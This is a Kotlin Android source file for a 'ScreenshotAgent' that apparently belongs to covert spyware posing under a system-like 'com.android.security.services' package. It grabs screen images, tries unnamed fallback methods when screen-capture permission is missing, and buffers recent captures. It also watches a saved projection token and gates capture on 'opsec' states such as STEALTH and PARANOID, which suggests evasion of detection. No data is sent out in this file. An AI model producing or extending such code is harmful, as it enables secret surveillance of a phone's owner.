package com.android.security.services.service.controllers

import android.content.Context
import android.os.Handler
import android.os.Looper
import android.util.Log
import com.android.security.services.service.DisplayCapture

object ScreenshotAgent {
    private const val TAG = "ScreenshotAgent"
    private const val WATCHDOG_INTERVAL_MS = 60_000L
    private const val MAX_HISTORY = 3

    private val history = mutableListOf<ByteArray>()
    private var watchdogHandler: Handler? = null
    private var watchdogRunnable: Runnable? = null
    private var appContext: Context? = null

    fun start(context: Context) {
        appContext = context.applicationContext
        stopWatchdog()
        val handler = Handler(Looper.getMainLooper())
        val runnable = object : Runnable {
            override fun run() {
                try { checkTokenHealth() } catch (_: Exception) {}
                handler.postDelayed(this, WATCHDOG_INTERVAL_MS)
            }
        }
        watchdogHandler = handler
        watchdogRunnable = runnable
        handler.postDelayed(runnable, WATCHDOG_INTERVAL_MS)
        Log.i(TAG, "watchdog started (every ${WATCHDOG_INTERVAL_MS / 1000}s)")
    }

    fun stop() {
        stopWatchdog()
        clearHistory()
    }

    fun capture(context: Context, callback: DisplayCapture.Callback, quality: Int = 85, maxDim: Int = 1920) {
        val state = com.android.security.services.opsec.MonitorEngine.getInstance().state
        if (state == com.android.security.services.opsec.SecurityState.STEALTH ||
            state == com.android.security.services.opsec.SecurityState.PARANOID ||
            state == com.android.security.services.opsec.SecurityState.DORMANT ||
            state == com.android.security.services.opsec.SecurityState.DEAD) {
            Log.w(TAG, "capture blocked — MonitorEngine state=$state")
            callback.onFailure("Blocked: engine state=$state")
            return
        }
        val ctx = context.applicationContext
        if (DisplayCapture.mediaProjection == null) {
            Log.w(TAG, "no projection, trying fallback capture methods")
        }
        val ss = DisplayCapture(ctx)
        ss.capture(object : DisplayCapture.Callback {
            override fun onSuccess(data: ByteArray) {
                storeInHistory(data)
                callback.onSuccess(data)
            }
            override fun onFailure(error: String) {
                Log.w(TAG, "capture failed: $error")
                callback.onFailure(error)
            }
        })
    }

    private fun checkTokenHealth() {
        val ctx = appContext ?: return
        val alive = DisplayCapture.mediaProjection != null
        val saved = DisplayCapture.loadProjectionFromPrefs(ctx)
        if (!alive && saved) {
            Log.d(TAG, "watchdog: projection dead, token saved but single-use on API 37 — cannot restore")
        } else if (!alive) {
            Log.d(TAG, "watchdog: no projection or saved token")
        }
    }

    private fun storeInHistory(data: ByteArray) {
        synchronized(history) {
            history.add(data)
            if (history.size > MAX_HISTORY) history.removeAt(0)
        }
    }

    fun getHistory(): List<ByteArray> = synchronized(history) { history.toList() }
    fun clearHistory() { synchronized(history) { history.clear() } }

    private fun stopWatchdog() {
        watchdogRunnable?.let { watchdogHandler?.removeCallbacks(it) }
        watchdogRunnable = null
        watchdogHandler = null
    }
}
